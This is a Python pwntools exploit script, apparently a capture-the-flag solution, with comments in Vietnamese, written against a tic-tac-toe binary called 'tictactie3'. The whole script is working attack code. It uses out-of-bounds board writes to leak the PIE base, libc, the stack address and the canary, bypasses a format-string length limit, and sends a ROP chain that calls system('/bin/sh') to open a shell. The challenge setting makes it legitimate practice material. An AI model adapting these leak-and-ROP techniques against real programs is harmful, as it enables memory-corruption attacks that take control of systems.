from pwn import *

context.binary = "./tictactie3"
exe = ELF("./tictactie3")
libc = ELF("./libc.so.6")

p = process(['./ld-linux-x86-64.so.2', './tictactie3'], env={"LD_PRELOAD": "./libc.so.6"})

def get_coords(offset):
    """
    Toán học: Tính toán 2 ký tự input (row, col) để tạo ra một (Offset) âm/dương tùy ý.
    Loại bỏ TẤT CẢ các ký tự whitespace khiến scanf() bị ngắt giữa chừng.
    """
    bad_chars =[9, 10, 11, 12, 13, 32] 
    for row in range(33, 127):
        if row in bad_chars: continue
        col = offset + 244 - 3 * row
        if 33 <= col <= 126 and col not in bad_chars:
            return chr(col).encode() + chr(row).encode()
    for row in range(1, 255):
        if row in bad_chars: continue
        col = offset + 244 - 3 * row
        if 1 <= col <= 255 and col not in bad_chars:
            return bytes([col, row])
    log.error(f"Cannot find coords for offset {offset}")

def parse_board(raw_board):
    """ Rút trích 8 bytes bị rải rác trên màn hình bàn cờ """
    idx1 = raw_board.find(b"  1 | ")
    idx2 = raw_board.find(b"  2 | ")
    idx3 = raw_board.find(b"  3 | ")
    
    a1, b1, c1 = raw_board[idx1+6:idx1+7], raw_board[idx1+10:idx1+11], raw_board[idx1+14:idx1+15]
    a2, b2, c2 = raw_board[idx2+6:idx2+7], raw_board[idx2+10:idx2+11], raw_board[idx2+14:idx2+15]
    a3, b3 = raw_board[idx3+6:idx3+7], raw_board[idx3+10:idx3+11]
    return (a1 + b1 + c1 + a2 + b2 + c2 + a3 + b3).ljust(8, b'\x00')

def play_until_end(needs_send=True):
    """ Xả các lượt đánh cho đến khi game tự kết thúc """
    if needs_send: p.sendline(b"b.") 
    while True:
        prompt = p.recvuntil([b"Your move (a1-c3): ", b"Play again? (y/n): "])
        if b"Play again?" in prompt:
            p.sendline(b"y")
            break
        p.sendline(b"b.")

def write_pointer_and_leak(target_addr, num_bytes=6):
    """ Quy trình leak bộ nhớ an toàn (Tắt in bàn cờ -> Ghi Pointer -> Bật in bàn cờ) """
    # 1. Tắt in bàn cờ (Offset -72)
    p.sendlineafter(b"Your character? (X/O): ", b"\x00")
    p.sendlineafter(b"Your move first? (y/n): ", b"n")
    p.sendlineafter(b"Your move (a1-c3): ", b"<&")
    p.sendlineafter(b"Your move (a1-c3): ", get_coords(-72))
    play_until_end(needs_send=False) 
    
    # 2. Ghi đè Pointer (Offset 16)
    for i in range(num_bytes):
        byte = p64(target_addr)[i:i+1]
        p.sendlineafter(b"Your character? (X/O): ", byte)
        p.sendlineafter(b"Your move first? (y/n): ", b"n")
        p.sendlineafter(b"Your move (a1-c3): ", b"<&")
        p.sendlineafter(b"Your move (a1-c3): ", get_coords(16 + i))
        play_until_end(needs_send=False)
        
    # 3. Bật lại in bàn cờ để leak
    p.sendlineafter(b"Your character? (X/O): ", b"\x01")
    p.sendlineafter(b"Your move first? (y/n): ", b"n")
    p.sendlineafter(b"Your move (a1-c3): ", b"<&")
    p.sendlineafter(b"Your move (a1-c3): ", get_coords(-72))
    board_leak = p.recvuntil(b"Your move (a1-c3): ")
    leak = u64(parse_board(board_leak))
    play_until_end(needs_send=True)
    return leak

# ======================================================================
# GIAI ĐOẠN 1: LEAK PIE BASE
log.info("--- 1. LEAKING PIE BASE ---")
p.sendlineafter(b"Your character? (X/O): ", b"\xd8")
p.sendlineafter(b"Your move first? (y/n): ", b"n")
p.sendlineafter(b"Your move (a1-c3): ", b"<&") # Bypass Anti-Cheat
p.sendlineafter(b"Your move (a1-c3): ", b"q1") # Trỏ pointer vào chính nó

board_leak = p.recvuntil(b"Your move (a1-c3): ")
pie_base = u64(parse_board(board_leak)) - 0x40d8
exe.address = pie_base
log.success(f"PIE Base: {hex(pie_base)}")
play_until_end(needs_send=True)

# GIAI ĐOẠN 2 & 3: LEAK LIBC, STACK & CANARY
log.info("--- 2 & 3. LEAKING LIBC & STACK ---")
libc.address = write_pointer_and_leak(exe.got['puts'], 2) - libc.sym['puts']
log.success(f"Libc Base: {hex(libc.address)}")

stack_leak = write_pointer_and_leak(libc.sym['environ'], 6)
canary = write_pointer_and_leak(stack_leak - 0x140, 6) # Offset 0x140 tới Canary
log.success(f"Canary: {hex(canary)}")

# GIAI ĐOẠN 4: HACK FORMAT STRING & BUFFER OVERFLOW (ROP)
log.info("--- 4. EXECUTING ROP TO SHELL ---")
bad_chars =[b'\x09', b'\x0a', b'\x0b', b'\x0c', b'\x0d', b'\x20']
if any(b in p64(canary) for b in bad_chars):
    log.error("Xui xẻo: Canary chứa ký tự cách. Hãy chạy lại Script (Xác suất 2%)!")

rop = ROP(libc)
rop.raw(rop.ret) # Alignment movaps
rop.system(next(libc.search(b"/bin/sh\x00")))

payload = b"AAA" + p64(canary) + b"B"*8 + rop.chain()

# Dùng ký tự 's' để hóa phép "%2s" thành "%ss" (Vô hiệu hóa giới hạn nhập)
p.sendlineafter(b"Your character? (X/O): ", b"s")
p.sendlineafter(b"Your move first? (y/n): ", b"n")
p.sendlineafter(b"Your move (a1-c3): ", b"<&") # Bypass anti cheat
p.sendlineafter(b"Your move (a1-c3): ", b"B&") # OOB vào offset -64 (Format String)
p.sendlineafter(b"Your move (a1-c3): ", b"b.") # Thua game

# Gửi Payload vào câu hỏi Play again
p.sendlineafter(b"Play again? (y/n): ", payload)

p.interactive()